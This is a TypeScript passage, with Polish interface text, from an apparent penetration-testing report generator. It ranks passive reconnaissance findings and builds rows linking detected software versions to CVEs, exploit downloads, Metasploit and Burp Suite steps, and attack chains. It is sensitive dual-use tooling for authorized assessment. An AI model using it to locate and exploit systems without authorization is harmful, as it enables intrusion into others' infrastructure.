  if (f.pageInfo?.subpages?.length) add("info", "Przeanalizowane podstrony same-origin", `${f.pageInfo.subpages.length} podstron: ${f.pageInfo.subpages.map(s => `${s.url}${s.forms ? ` (${s.forms} form.)` : ""}`).slice(0, 6).join(", ")}`, "Uwzględnij podstrony w Site map Burpa i sprawdź ich formularze (CSRF, metoda POST dla haseł, action) oraz nowe parametry/endpointy.");
  const recon: string[] = [];
  if (f.subdomainCount) recon.push(`${f.subdomainCount} realnych subdomen`);
  if (f.discoveredSubdomains?.length) recon.push(`${f.discoveredSubdomains.length} nazw z CT/OSINT`);
  if (f.waybackUrls?.length) recon.push(`${f.waybackUrls.length} historycznych URL`);
  if (f.srvRecords?.length) recon.push(`${f.srvRecords.length} SRV`);
  if (f.wellKnown?.length) recon.push(`${f.wellKnown.length} well-known`);
  if (f.entryPoints?.length) recon.push(`${f.entryPoints.length} punktów wejścia`);
  if (recon.length) add("info", "Rekonesans", recon.join(" · "), "Przejrzyj karty subdomen, Wayback, SRV i well-known; rozszerz testy o znalezione hosty i endpointy.");
  if (f.emailProviders?.length) add("info", "Infrastruktura e-mail", f.emailProviders.join(", "), "Uwzględnij dostawcę poczty w testach SPF/DMARC i konfiguracji kont.");
  if (f.bgpState) add("info", "Widoczność BGP", `${f.bgpState.announced} ogłoszonych · ${f.bgpState.withdrawn} wycofanych · ${f.bgpState.peers} źródeł RIS`, "Sprawdź kartę historii routingu, jeśli podejrzewasz zmianę ogłaszania prefiksu.");
  if (f.announcedPrefixCount) add("info", "Prefiksy ASN", `${f.announcedPrefixCount} prefiksów ogłaszanych przez ${f.asn ? `AS${asnNumber(f.asn)}` : "operatora"}`, "Porównaj zakres z faktycznie używanymi adresami i sprawdź, czy nie ma nieoczekiwanych ogłoszeń.");
  if (f.technologies?.length) {
    const withVersion = f.technologies.filter(t => t.version);
    if (withVersion.length) add("info", "Wersje aplikacji do weryfikacji", uniq(withVersion.map(t => `${t.name} ${t.version}`)).slice(0, 15).join(", "), "Porównaj z endoflife.date i NVD; wersja ujawniona w bannerze bywa nieaktualna lub celowo zmieniona. Burp Suite: nagłówki Server/X-Powered-By przechwyć w Proxy → HTTP history i porównaj z exploitami dla wersji.", verifiedLinksHtml(f, Object.values(f.cpeCves || {}).flat()));
  }
  if ((f.openPorts || []).length >= 10) add("info", "Duża liczba otwartych portów", `${f.openPorts!.length} portów wg danych pasywnych: ${f.openPorts!.slice(0, 20).join(", ")}`, "Dla każdego portu odpowiedz: czy usługa musi być publiczna? Jeśli nie — zamknij na firewallu albo ogranicz do VPN/allowlisty; nieznane usługi zidentyfikuj nmap -sV.");
  if (f.certWildcard) add("info", "Certyfikaty wildcard w CT", `${f.certWildcard} certyfikatów wildcard — subdomeny pod jednym certyfikatem nie widać osobno w CT`, "Nie polegaj na CT przy wyliczaniu hostów wildcard: uzupełnij rekonesans subdomen z DNS (sekcja DNS/subdomeny w Attack surface).");
  if (f.hostname && !f.securityTxt?.length) add("low", "Brak security.txt", "Brak pliku /.well-known/security.txt z kontaktem bezpieczeństwa.", "Opublikuj security.txt (RFC 9116) z adresem ds. zgłoszeń — ułatwia odpowiedzialne ujawnianie.");
  if (f.dnssecOk === false) add("low", "Brak potwierdzenia DNSSEC (AD)", "Resolver nie potwierdził podpisu DNSSEC dla domeny.", "Podpisz strefę DNSSEC albo sprawdź delegację/DS w rejestrze; zweryfikuj samodzielnie: dig +dnssec <domena> SOA.");
  try { if (f.httpFinalUrl && f.hostname && new URL(f.httpFinalUrl).hostname !== f.hostname.toLowerCase()) add("low", "Przekierowanie na inny host", `Cel kończy na ${new URL(f.httpFinalUrl).hostname} zamiast ${f.hostname} (${f.httpFinalUrl})`, "Potwierdź, czy to oczekiwana migracja/CDN; jeśli nieoczekiwane — zweryfikuj DNS/hosting i reguły przekierowań."); } catch {}
  if (f.mainCname) add("low", "Cel za CNAME", `Nazwa celu jest aliasem CNAME → ${f.mainCname}`, "Zweryfikuj własność i usługi docelowego hosta (OSINT/reverse IP); porzucony CNAME to ryzyko przejęcia subdomeny.");
  const versionedTechs = uniq((f.technologies || []).filter(t => t.name && t.version).map(t => `${t.name} ${t.version}`));
  if (versionedTechs.length) {
    const eolVersioned = (f.eolStatus || []).some(e => !e.supported);
    const versionCveIds = uniq((f.technologies || []).filter(t => t.name && t.version).flatMap(t => techCveIds(f, t)));
    const versionMatched = cveMatchedAppsBlockHtml(f, versionCveIds, 8);
    add(eolVersioned ? "high" : "medium", "Wersje aplikacji — gotowe exploity i payloady dla wykrytych wersji",
      `${versionedTechs.length} wersji z fingerprintu: ${versionedTechs.slice(0, 12).join(", ")}${versionedTechs.length > 12 ? " …" : ""}\nDla każdej wersji: potwierdź bannerem (nmap -sV / whatweb), sprawdź EOL i dopasuj PoC. Poniżej bezpośrednie pobrania zweryfikowanych exploitów (jeśli są) oraz wyszukiwarki gotowych payloadów per wersja (Exploit-DB, Sploitus, Packet Storm, Rapid7, GitHub, Vulners, NVD).`,
      "Wersja z bannera bywa nieaktualna lub celowo zmieniona — potwierdź ją plikiem changelog/readme albo odpowiedzią aplikacji. Dla wersji po EOL każdy błąd jest nienaprawialny. Burp Suite: Repeater 1:1 z payloadem z PoC; Intruder tylko na parametrze wskazanym w PoC; najpierw lab/staging.",
      appVersionExploitHtml(f, 12) + (versionMatched ? `<br>🎯 <b>CVE dopasowane do tych wersji — gotowe exploity do pobrania, wyszukiwarki i offline:</b><br>${versionMatched}` : ""));
  }
  if (!items.length) add("info", "Brak sygnałów ryzyka w danych pasywnych", "W tej sesji żadne źródło nie zwróciło sygnałów podatności, ekspozycji ani reputacji. To nie jest dowód bezpieczeństwa — brak danych ≠ brak podatności.", "Wykonaj baseline w uzgodnionym zakresie: nmap -sV na znanych portach, whatweb/nagłówki, certyfikat TLS (openssl s_client), wersje aplikacji vs endoflife.date/NVD, a dla web: Burp Target → Scope + HTTP history. Wynik zapisz jako punkt odniesienia do kolejnych skanów.");
  items.sort((a, b) => SEVERITY_RANK[a.severity] - SEVERITY_RANK[b.severity] || a.label.localeCompare(b.label));
  const labelMap: Record<Priority["severity"], string> = {
    critical: "🔴 Krytyczny", high: "🟠 Wysoki", medium: "🟡 Średni", low: "🔵 Niski", info: "⚪ Informacyjny",
  };
  const counts = items.reduce((acc, item) => { acc[item.severity]++; return acc; }, { critical: 0, high: 0, medium: 0, low: 0, info: 0 } as Record<Priority["severity"], number>);
  const rows: Row[] = [
    { k: "Podsumowanie", v: `${items.length} priorytetów · krytyczne: ${counts.critical} · wysokie: ${counts.high} · średnie: ${counts.medium} · niskie: ${counts.low} · info: ${counts.info}` },
    { k: "Jak czytać tę kartę", v: "Zebrane sygnały pochodzą z pasywnych źródeł OSINT, publicznych rejestrów i odczytów konfiguracyjnych wykonanych przez skaner. Lista jest sortowana od najwyższego potencjalnego wpływu; poziom opisuje pilność sprawdzenia, a nie pewność wykorzystania. Każdy punkt zawiera zaobserwowany szczegół oraz praktyczny następny krok. Brak punktu oznacza brak sygnału w dostępnych odpowiedziach, nie gwarancję bezpieczeństwa. Pracuj od góry listy (najwyższa pilność): przy każdym punkcie najpierw potwierdź obserwację komendą z treści, dopiero potem testuj głębiej w Burpie i narzędziach z Attack surface." },
    { k: "Zakres danych", v: "Uwzględniane są m.in. takeover i osierocone rekordy, AXFR, CVE/KEV/EPSS z klikalnymi linkami do exploitów (Exploit-DB, GitHub PoC, Packet Storm, Rapid7/Metasploit) oraz podpowiedziami Burp Suite przy każdym sygnale, ekspozycja portów i paneli, DNSBL, CORS, nagłówki i cookies, formularze oraz metody HTTP, TLS i certyfikaty CT, DNS (SOA/CAA/DS/DNSKEY) i poczta (SPF/DMARC/DKIM), RPKI/BGP, subdomeny, technologie, endpointy oraz historyczne ślady OSINT. Zestaw zależy od celu i dostępności źródeł." },
    { k: "Legenda i weryfikacja", v: "🔴 krytyczny · 🟠 wysoki · 🟡 średni · 🔵 niski · ⚪ informacyjny\nPotwierdź obserwację bezpośrednio na zasobie i sprawdź jej aktualność, zakres oraz kontekst właściciela. Wersje z bannerów, wyniki reputacyjne, dane historyczne i dopasowania CVE mogą być niepełne albo nieaktualne; nie traktuj ich samodzielnie jako dowodu podatności." },
  ];
  {
    const profile: string[] = [];
    const targetLabel = [f.hostname, f.ip].filter(Boolean).join(" / ");
    if (targetLabel) profile.push(`Cel: ${targetLabel}${f.ptr ? ` · PTR ${f.ptr}` : ""}`);
    const netCtx = [f.asn ? `AS${asnNumber(f.asn)}` : "", f.asnName || f.org || "", f.country || ""].filter(Boolean);
    if (netCtx.length) profile.push(`Sieć/właściciel: ${netCtx.join(" · ")}`);
    const ipCtx = [f.prefix && `prefiks ${f.prefix}`, f.ipRangeStart || f.ipRangeEnd ? `zakres ${[f.ipRangeStart, f.ipRangeEnd].filter(Boolean).join("–")}` : "", f.rir && `RIR ${f.rir}`, f.allocationName || f.allocation].filter(Boolean);
    if (ipCtx.length) profile.push(`Adresacja: ${ipCtx.join(" · ")}`);
    const domCtx = [f.baseDomain && `domena bazowa ${f.baseDomain}`, f.domainRegistrar && `rejestrator ${f.domainRegistrar}`, f.domainCreated && `utworzona ${f.domainCreated.slice(0, 10)}${f.domainAgeDays !== undefined ? ` (${f.domainAgeDays} dni)` : ""}`, f.domainExpires && `wygasa ${f.domainExpires.slice(0, 10)}${f.domainExpiryDays !== undefined ? ` (za ${f.domainExpiryDays} dni)` : ""}`].filter(Boolean);
    if (domCtx.length) profile.push(`Domena: ${domCtx.join(" · ")}`);
    if (f.isp && f.isp !== f.asnName && f.isp !== f.org) profile.push(`ISP / dostęp: ${f.isp}`);
    if (f.shodanTags?.length || f.shodanRisks?.length || f.riskScore !== undefined) {
      const repCtx = [f.riskScore !== undefined && `risk score ${f.riskScore}`, f.abuse?.length && `abuse ${f.abuse.slice(0, 2).join(", ")}`, f.shodanTags?.length && `Shodan: ${f.shodanTags.slice(0, 8).join(", ")}`, f.shodanRisks?.length && `ryzyka Shodan: ${f.shodanRisks.slice(0, 5).join(", ")}`].filter(Boolean);
      if (repCtx.length) profile.push(`Reputacja/kontekst: ${repCtx.join(" · ")}`);
    }
    if (f.subdomainRisk) profile.push(`Ryzyko subdomen: ${f.subdomainRisk.score}/100 · ${f.subdomainRisk.label}`);
    if (f.riskyServices?.length) profile.push(`Ryzykowne usługi: ${f.riskyServices.slice(0, 12).join(", ")}${f.riskyServices.length > 12 ? " …" : ""}`);
    const invCtx = [f.hostnames?.length && `${f.hostnames.length} hostów na współdzielonym IP (${f.hostnames.slice(0, 6).join(", ")})`, f.reverseIpCount !== undefined && `reverse IP: ${f.reverseIpCount} domen`, f.networkCidr && `sieć ${f.networkCidr}`, f.baseDomain && `baza ${f.baseDomain}`].filter(Boolean);
    if (invCtx.length) profile.push(`Inwentarz: ${invCtx.join(" · ")}`);
    const edge = [f.edgeProvider && `CDN/${f.edgeProvider}`, f.waf && `WAF: ${f.waf}`, f.dnsProvider && `DNS: ${f.dnsProvider}`].filter(Boolean);
    if (edge.length) profile.push(`Warstwa brzegowa: ${edge.join(" · ")}`);
    const httpCtx = [f.httpTitle && `tytuł „${f.httpTitle}”`, f.serverHeader && `Server: ${f.serverHeader}`, f.poweredBy && `X-Powered-By: ${f.poweredBy}`].filter(Boolean);
    if (httpCtx.length) profile.push(`HTTP: ${httpCtx.join(" · ")}`);
    const techCtx = uniq((f.technologies || []).map(t => `${t.name}${t.version ? ` ${t.version}` : ""}`));
    if (techCtx.length) profile.push(`Technologie (${techCtx.length}): ${techCtx.slice(0, 18).join(", ")}${techCtx.length > 18 ? " …" : ""}`);
    if (f.openPorts?.length) profile.push(`Otwarte porty (${f.openPorts.length}): ${f.openPorts.slice(0, 25).join(", ")}${f.openPorts.length > 25 ? " …" : ""}`);
    if (f.openAdminPanels?.length) profile.push(`Panele administracyjne: ${f.openAdminPanels.slice(0, 10).join(", ")}`);
    const subCount = f.subdomainCount ?? f.discoveredSubdomains?.length;
    if (subCount) profile.push(`Subdomeny/OSINT: ${subCount}${f.entryPoints?.length ? ` · punkty wejścia: ${f.entryPoints.length}` : ""}`);
    if (f.cveDetails?.length || f.cves?.length) {
      const cves = f.cveDetails || [];
      const crit = cves.filter(c => (c.cvss || 0) >= 9).length;
      profile.push(`Podatności: ${f.cves?.length || cves.length} CVE · KEV ${f.kevCves?.length || 0} · CVSS≥9 ${crit}${f.epssMax !== undefined ? ` · max EPSS ${(f.epssMax * 100).toFixed(1)}%` : ""}${f.cpeCveCount ? ` · CPE/wersja ${f.cpeCveCount}` : ""}`);
    }
    if (f.eolStatus?.length) profile.push(`EOL: ${f.eolStatus.filter(e => !e.supported).length} wersji po EOL`);
    if (f.dnsblListed?.length) profile.push(`Reputacja: ${f.dnsblListed.length} wpisów DNSBL`);
    if (f.otxPulses) profile.push(`OTX: ${f.otxPulses} pulsów${f.otxMalwareCount ? ` · ${f.otxMalwareCount} próbek malware` : ""}`);
    if (f.httpMethods?.length) profile.push(`Metody HTTP: ${f.httpMethods.join(", ")}`);
    if (f.pageInfo) {
      const fe: string[] = [];
      if (f.pageInfo.forms) fe.push(`${f.pageInfo.forms} formularzy${f.pageInfo.passwordForms ? ` (${f.pageInfo.passwordForms} z hasłem)` : ""}`);
      if (f.pageInfo.scripts) fe.push(`${f.pageInfo.scripts} skryptów`);
      if (f.pageInfo.iframes) fe.push(`${f.pageInfo.iframes} iframe`);
      if (f.pageInfo.endpoints?.length) fe.push(`${f.pageInfo.endpoints.length} endpointów: ${f.pageInfo.endpoints.slice(0, 10).join(", ")}${f.pageInfo.endpoints.length > 10 ? " …" : ""}`);
      if (f.pageInfo.params?.length) fe.push(`${f.pageInfo.params.length} parametrów: ${f.pageInfo.params.slice(0, 15).join(", ")}${f.pageInfo.params.length > 15 ? " …" : ""}`);
      if (f.pageInfo.jsFiles?.length) fe.push(`${f.pageInfo.jsFiles.length} plików JS`);
      if (f.pageInfo.jsLibraries?.length) fe.push(`biblioteki: ${f.pageInfo.jsLibraries.slice(0, 8).join(", ")}`);
      if (f.pageInfo.subpages?.length) fe.push(`${f.pageInfo.subpages.length} podstron`);
      if (f.pageInfo.sourceMaps?.length) fe.push(`${f.pageInfo.sourceMaps.length} source map (⚠️)`);
      if (f.pageInfo.externalScriptHosts?.length) fe.push(`hosty skryptów: ${f.pageInfo.externalScriptHosts.slice(0, 6).join(", ")}`);
      if (fe.length) profile.push(`Frontend/JS: ${fe.join(" · ")}`);
    }
    if (f.exposures?.length) profile.push(`Ujawnione ścieżki/pliki (${f.exposures.length}): ${f.exposures.slice(0, 8).map(e => `${e.path} [${e.severity}]`).join(", ")}${f.exposures.length > 8 ? " …" : ""}`);
    if (f.htmlSecrets?.length) profile.push(`Sekrety/tokeny w HTML: ${f.htmlSecrets.length} (zredagowane; weryfikacja i rotacja)`);
    if (f.corsIssues?.length) profile.push(`CORS: ${f.corsIssues.length} problemów`);
    if (f.cookieIssues?.length) profile.push(`Cookies: ${f.cookieIssues.length} uwag`);
    if (f.formFindings?.length) profile.push(`Formularze — uwagi: ${f.formFindings.length} (metoda/CSRF/action)`);
    if (f.pageFindings?.length) profile.push(`Ryzyka frontendu: ${f.pageFindings.length}`);
    if (f.wpChecks?.length) profile.push(`WordPress: ${f.wpChecks.length} komponentów (nieaktualne: ${f.wpChecks.filter(c => c.outdated).length})`);
    if (f.osvFindings?.length) profile.push(`OSV.dev: ${f.osvFindings.length} podatności pakietów (${f.osvChecked || 0} sprawdzonych)`);
    if (f.waybackUrls?.length) profile.push(`Wayback: ${f.waybackUrls.length} historycznych URL-i`);
    if (f.entryPoints?.length) profile.push(`Punkty wejścia (${f.entryPoints.length}): ${f.entryPoints.slice(0, 10).join(", ")}${f.entryPoints.length > 10 ? " …" : ""}`);
    if (f.takeoverDetails?.length) profile.push(`Takeover: ${f.takeoverDetails.filter(d => d.state === "confirmed").length} potwierdzonych · ${f.takeoverDetails.filter(d => d.state === "dangling").length} dangling`);
    if (f.zoneTransfer?.length) profile.push(`AXFR: otwarty (${f.zoneTransfer.length} rekordów)`);
    if (f.tlsLatest || f.certCount !== undefined) profile.push(`TLS/CT: ${[f.tlsLatest?.issuer && `wystawca ${f.tlsLatest.issuer}`, f.tlsLatest?.notAfter && `ważny do ${f.tlsLatest.notAfter.slice(0, 10)}`, f.certCount !== undefined && `certów ${f.certCount}`, f.certExpired && `wygasłych ${f.certExpired}`, f.certWildcard && `wildcard ${f.certWildcard}`].filter(Boolean).join(" · ")}`);
    if (f.spfPolicy || f.dmarcPolicy || f.dkimSelectors?.length || f.caaRecords?.length) profile.push(`Poczta/DNS: SPF ${f.spfPolicy || "brak"} · DMARC ${f.dmarcPolicy || "brak"}${f.dkimSelectors?.length ? ` · DKIM ${f.dkimSelectors.join(", ")}` : ""}${f.caaChecked ? ` · CAA ${f.caaRecords?.length ? f.caaRecords.length : "brak"}` : ""}${f.dnssecOk === true ? " · DNSSEC ✅" : f.dnssecOk === false ? " · DNSSEC brak AD" : ""}`);
    if (f.urlscanTech?.length) profile.push(`URLScan technologie: ${f.urlscanTech.slice(0, 10).join(", ")}`);
    if (f.securityHeadersMissing?.length) profile.push(`Brakujące nagłówki bezpieczeństwa: ${f.securityHeadersMissing.slice(0, 8).join(", ")}`);
    if (profile.length) rows.push({ k: "🎯 Profil celu (kontekst dla pentestera)", v: profile.join("\n") });
  }
  {
    const sec: string[] = [];
    if (f.tlsLatest) {
      const tlsBits: string[] = [];
      if (f.tlsLatest.issuer) tlsBits.push(`wystawca ${f.tlsLatest.issuer}`);
      if (f.tlsLatest.notAfter) {
        const days = Math.ceil((new Date(f.tlsLatest.notAfter).getTime() - Date.now()) / 864e5);
        tlsBits.push(`ważny do ${f.tlsLatest.notAfter}${Number.isFinite(days) ? days < 0 ? ` (wygasł ${-days} dni temu)` : ` (za ${days} dni)` : ""}`);
      }
      if (f.tlsLatest.names?.length) tlsBits.push(`SAN: ${f.tlsLatest.names.slice(0, 6).join(", ")}${f.tlsLatest.names.length > 6 ? " …" : ""}`);
      if (tlsBits.length) sec.push(`TLS: ${tlsBits.join(" · ")}`);
    }
    if (f.certCount !== undefined) sec.push(`Certyfikaty CT: ${f.certCount}${f.certExpired ? ` · wygasłe: ${f.certExpired}` : ""}${f.certWildcard ? ` · wildcard: ${f.certWildcard}` : ""}`);
    if (f.caaRecords?.length) sec.push(`CAA (kto może wydawać certyfikaty): ${f.caaRecords.slice(0, 4).join("; ")}`);
    if (f.dnssecOk !== undefined) sec.push(`DNSSEC: ${f.dnssecOk ? "✅ potwierdzony (AD)" : "⚠️ brak potwierdzenia AD"}${f.dnsProvider ? ` · DNS: ${f.dnsProvider}` : ""}`);
    else if (f.dnsProvider) sec.push(`DNS provider: ${f.dnsProvider}`);
    if (f.wildcardDns) sec.push(`⚠️ Wildcard DNS: ${f.wildcardDns}`);
    if (f.spfPolicy || f.dmarcPolicy || f.dkimSelectors?.length || f.mtaStsFound || f.bimiFound) {
      sec.push(`Poczta: SPF ${f.spfPolicy || "brak"} · DMARC ${f.dmarcPolicy || "brak"}${f.dmarcTestMode ? " (t=y — nie egzekwuje)" : ""}${f.dmarcInherited ? " (dziedziczony)" : ""} · DKIM: ${f.dkimSelectors?.length ? f.dkimSelectors.join(", ") : "nie wykryto selektora"} · MTA-STS ${f.mtaStsFound ? "✅" : "—"}${f.bimiFound ? " · BIMI ✅" : ""}`);
    }
    if (f.securityScore !== undefined) sec.push(`Nagłówki bezpieczeństwa: ${f.securityScore}% (${securityGrade(f.securityScore).grade})${f.waf ? ` · WAF: ${f.waf}` : ""}${f.edgeProvider ? ` · CDN: ${f.edgeProvider}` : ""}`);
    if (f.domainAgeDays !== undefined) sec.push(`Domena: wiek ${f.domainAgeDays} dni${f.domainExpiryDays !== undefined ? ` · wygasa za ${f.domainExpiryDays} dni` : ""}`);
    if (f.securityTxt?.length) sec.push(`security.txt: ✅ ${f.securityTxt.slice(0, 2).join(" | ")}`); else if (f.hostname) sec.push("security.txt: brak (RFC 9116)");
    if (sec.length) rows.push({ k: "🔐 TLS / DNS / poczta — stan ochrony (szybki audyt konfiguracji)", v: sec.join("\n") });
  }
  {
    // Kompaktowy inwentarz techniczny celu — fakty, które nie trafiły do pojedynczych priorytetów, ale porządkują obraz przed testem.
    const inv: string[] = [];
    if (f.nameservers?.length) inv.push(`NS: ${f.nameservers.slice(0, 6).join(", ")}`);
    if (f.mxRecords?.length) inv.push(`MX: ${f.mxRecords.slice(0, 6).join("; ")}`);
    if (f.soaRecord) inv.push(`SOA: ${f.soaRecord.slice(0, 180)}`);
    if (f.dnssecRecords?.length) inv.push(`DS/DNSKEY: ${f.dnssecRecords.slice(0, 4).join("; ")}`);
    if (f.httpsRecords?.length) inv.push(`HTTPS/SVCB: ${f.httpsRecords.slice(0, 3).join(" · ")}`);
    if (f.tlsaRecords?.length) inv.push(`TLSA: ${f.tlsaRecords.slice(0, 3).join(" · ")}`);
    if (f.certIssuers?.length) inv.push(`Wystawcy CT: ${f.certIssuers.slice(0, 6).join(", ")}`);
    if (f.saasServices?.length) inv.push(`SaaS (TXT): ${f.saasServices.slice(0, 10).join(", ")}`);
    if (f.webUrls?.length) inv.push(`Adresy web: ${f.webUrls.slice(0, 8).join(", ")}`);
    if (f.robotsDisallow?.length) inv.push(`robots.txt: ${f.robotsDisallow.length} wpisów (${f.robotsDisallow.slice(0, 8).join(", ")})`);
    if (f.sitemaps?.length) inv.push(`Sitemap: ${f.sitemaps.slice(0, 5).join(", ")}`);
    if (f.commonSubdomains?.length) inv.push(`Subdomeny (słownik): ${f.commonSubdomains.slice(0, 12).map(s => s.name).join(", ")}`);
    if (f.internalLinks?.length) inv.push(`Linki wewnętrzne z HTML: ${f.internalLinks.length}`);
    if (f.externalLinks?.length || f.externalHosts?.length) inv.push(`Linki zewnętrzne: ${f.externalLinks?.length || 0}${f.externalHosts?.length ? ` · hosty: ${f.externalHosts.slice(0, 8).join(", ")}` : ""}`);
    if (f.htmlEmails?.length) inv.push(`E-maile w HTML: ${f.htmlEmails.slice(0, 8).join(", ")}`);
    if (f.otxTags?.length) inv.push(`OTX tagi: ${f.otxTags.slice(0, 10).join(", ")}`);
    if (f.bgpLgNextHops?.length) inv.push(`BGP next-hop: ${f.bgpLgNextHops.slice(0, 6).join(", ")}`);
    if (f.shodanTagDetails?.length) inv.push(`Shodan szczegóły: ${f.shodanTagDetails.slice(0, 6).join(" · ")}`);
    if (f.securityHeaderIssues?.length) inv.push(`Uwagi do nagłówków: ${f.securityHeaderIssues.slice(0, 5).join(" · ")}`);
    if (f.uncommonHeaders?.length) inv.push(`Nietypowe nagłówki: ${f.uncommonHeaders.slice(0, 6).join(" · ")}`);
    if (f.cacheControl) inv.push(`Cache-Control: ${f.cacheControl}`);
    if (f.xRobotsTag) inv.push(`X-Robots-Tag: ${f.xRobotsTag}`);
    if (f.reportingHeaders?.length) inv.push(`Raportowanie: ${f.reportingHeaders.slice(0, 4).join(" · ")}`);
    if (f.charset || f.compression) inv.push(`Kodowanie/kompresja: ${[f.charset && `charset ${f.charset}`, f.compression && f.compression].filter(Boolean).join(" · ")}`);
    if (f.headerFindings?.length) inv.push(`Ustalenia nagłówków: ${f.headerFindings.slice(0, 5).join(" · ")}`);
    if (f.emailSecurity) inv.push(`Ochrona e-mail: ${f.emailSecurity}`);
    if (f.spamAppears) inv.push(`StopForumSpam: ${f.spamAppears} zgłoszeń${f.spamFrequency !== undefined ? ` (częstotliwość ${f.spamFrequency})` : ""}`);
    if (inv.length) rows.push({ k: "🗂️ Inwentarz i kontekst techniczny celu (fakty porządkujące test)", v: inv.join("\n") });
  }
  {
    // Wszystkie CVE powiązane z wykrytymi aplikacjami/wersjami (CPE + opisy), nie tylko pierwsza dziesiątka listy —
    // sortowane wg KEV/CVSS/EPSS, z bezpośrednimi pobraniami PoC, wyszukiwarkami i komendą msfconsole.
    const metaById = new Map((f.cveDetails || []).map(c => [c.id.toUpperCase(), c]));
    const allIds = uniq([
      ...(f.cveDetails || []).map(c => c.id.toUpperCase()),
      ...Object.values(f.cpeCves || {}).flat().map(id => id.toUpperCase()),
      ...Object.values(f.productCves || {}).flat().map(id => id.toUpperCase()),
    ]).filter(id => /^CVE-\d{4}-\d+$/.test(id));
    const matched: Array<{ id: string; html: string; rank: number }> = [];
    for (const id of allIds) {
      const appHtml = cveMatchedAppsHtml(f, id);
      if (!appHtml) continue;
      const m = metaById.get(id);
      const links = f.exploitPoCs?.[id] || [];
      const rank = (m?.kev ? 1000 : 0) + (m?.cvss || 0) * 10 + (m?.epss || 0) * 100 + (links.length ? 25 : 0);
      matched.push({
        id, rank,
        html: `<b>${esc(id)}</b>${m?.kev ? " 🔥KEV" : ""}${m?.cvss !== undefined ? ` · CVSS ${m.cvss}` : ""}${m?.epss !== undefined ? ` · EPSS ${(m.epss * 100).toFixed(1)}%` : ""}${links.length ? ` · ${links.length} PoC` : ""}${m?.title ? ` — ${esc(m.title.slice(0, 130))}` : ""}${m?.kevDue ? ` (KEV due ${esc(m.kevDue.slice(0, 10))})` : ""}<br>&nbsp;&nbsp;${appHtml}`,
      });
    }
    matched.sort((a, b) => b.rank - a.rank);
    if (matched.length) {
      rows.push({
        k: "🎯 CVE dopasowane do aplikacji — gotowe exploity dla wykrytej wersji (pobranie → wyszukiwarki → searchsploit)",
        v: `Poniżej CVE powiązane z wykrytą aplikacją/wersją (${matched.length}; pokazano ${Math.min(matched.length, 15)}, kolejność wg KEV/CVSS/EPSS i dostępności PoC). Link ⤓ prowadzi do pobrania payloadu (Exploit-DB /download, raw GitHub, moduł MSF), 🔎 do wyszukiwarek, a ⌨️ do komend lokalnych. Przy każdym PoC jest podpowiedź Burp (co zrobić w Repeaterze) i msfconsole (use/check dla zweryfikowanego modułu albo search cve:). Najpierw potwierdź wersję (nmap -sV/whatweb/plik), potem odtwórz żądanie 1:1 w Burp Repeaterze; pełne PoC najpierw na kopii/labie.<br>${matched.slice(0, 15).map(x => x.html).join("<br>")}${matched.length > 15 ? `<br><i>… +${matched.length - 15} kolejnych CVE dopasowanych do aplikacji — pełna lista w karcie „🎯 CVE — priorytetyzacja”.</i>` : ""}`,
        html: true,
      });
    }
  }
  {
    const matrix = exploitMatrixHtml(f, 12);
    if (matrix) rows.push({ k: "🧨 Exploit matrix — aplikacja/wersja → CVE → pobranie PoC → wyszukiwarki → msfconsole", v: matrix, html: true });
  }
  {
    const playbook = cveExploitPlaybookHtml(f);
    if (playbook) rows.push({ k: "🧨 Playbook exploitów CVE — aplikacja/wersja → pobranie PoC → test w Burpie → dowód", v: playbook, html: true });
  }
  {
    const osv = osvFindingsHtml(f);
    if (osv) rows.push({ k: "📦 OSV.dev — podatności pakietów open-source wykrytych wersji (npm/PyPI/Packagist/RubyGems/Maven)", v: osv, html: true });
  }
  rows.push({ k: "🗺️ Plan pracy (kolejność wg wpływu)", v: items.slice(0, 8).map((it, i) => `${i + 1}. [${labelMap[it.severity]}] ${it.label}${it.action ? ` → ${it.action}` : ""}`).join("\n") });
  rows.push({ k: "🧠 Brief operacyjny — co wiemy o celu i od czego zacząć (dla pentestera)", v: attackSurfaceBrief(f) });
  rows.push({ k: "🛣️ Najbardziej obiecujące ścieżki ataku (dane → hipoteza → narzędzie → Burp → dowód)", v: attackPathsHtml(f), html: true });
  rows.push({ k: "🧰 Burp Suite — co możesz zrobić z tą wiedzą (cel → narzędzie → efekt → dowód)", v: burpWhatCanIDo(f) });
  rows.push({ k: "🧰 Burp Suite — konfiguracja projektu, scope, proxy, sesja, BApps (krok po kroku)", v: burpSetupGuide(f) });
  rows.push({ k: "🧩 Burp Suite — BApps i technika pod wykryty stack", v: burpStackPlaybook(f).map(line => `• ${line}`).join("\n") });
  rows.push({ k: "🧩 Burp Suite — co zrobić z ustaleniami tego skanu (ustalenie → akcja → dowód)", v: burpFindingPlaybook(f).join("\n") });
  rows.push({ k: "🔬 Plan testów per technologia (co / czym / dowód)", v: techPentestChecklist(f).join("\n") });
  rows.push({ k: "🧭 OWASP Top 10 (2021) — sygnały w tym celu, test w Burp, wymagany dowód", v: owaspTop10Checklist(f).join("\n") });
  rows.push({ k: "🎖️ MITRE ATT&CK — techniki dopasowane do sygnałów (hipoteza → test → dowód)", v: attackTechniques(f).join("\n") });
  rows.push({ k: "⛓️ Łańcuchy ataku / scenariusze (co z czym łączyć)", v: attackChains(f).join("\n") });
  rows.push({ k: "🧰 Kali Linux — skrót narzędzi dopasowanych do celu (pełny arsenał z komendami i opisami w Attack surface)", v: kaliQuickTools(f) });
  items.forEach((item, index) => {
    const srcLine = `\nŹródło danych: ${prioritySource(item.label)}`;
    const guide = priorityPentestGuide(f, item.label, item.detail);
    const base = item.links ? `${esc(item.detail)}${item.action ? `\n→ ${esc(item.action)}` : ""}${esc(srcLine)}${esc(guide)}` : `${item.detail}${item.action ? `\n→ ${item.action}` : ""}${srcLine}${guide}`;
    rows.push({ k: `${index + 1}. ${labelMap[item.severity]} — ${item.label}`, v: `${base}${item.links || ""}`, html: Boolean(item.links) });
  });
  return { title: "🧭 Priorytety (dane pasywne)", rows };
}
/** Zbiorczy raport pokrycia darmowych źródeł (bez kluczy API) — co zwróciło dane w tej sesji, a czego brakuje. */
function freeSourceCoverageLines(f: Facts): string {
  const line = (name: string, ok: boolean, detail: string) => `${ok ? "✅" : "⚠️"} ${name}: ${detail}`;
  const lines: string[] = [];
  const ports = f.openPorts?.length || 0;
  const portSrc = f.portDetails?.length ? uniq(f.portDetails.map(p => p.source).filter(Boolean) as string[]).join("/") : "Shodan InternetDB";
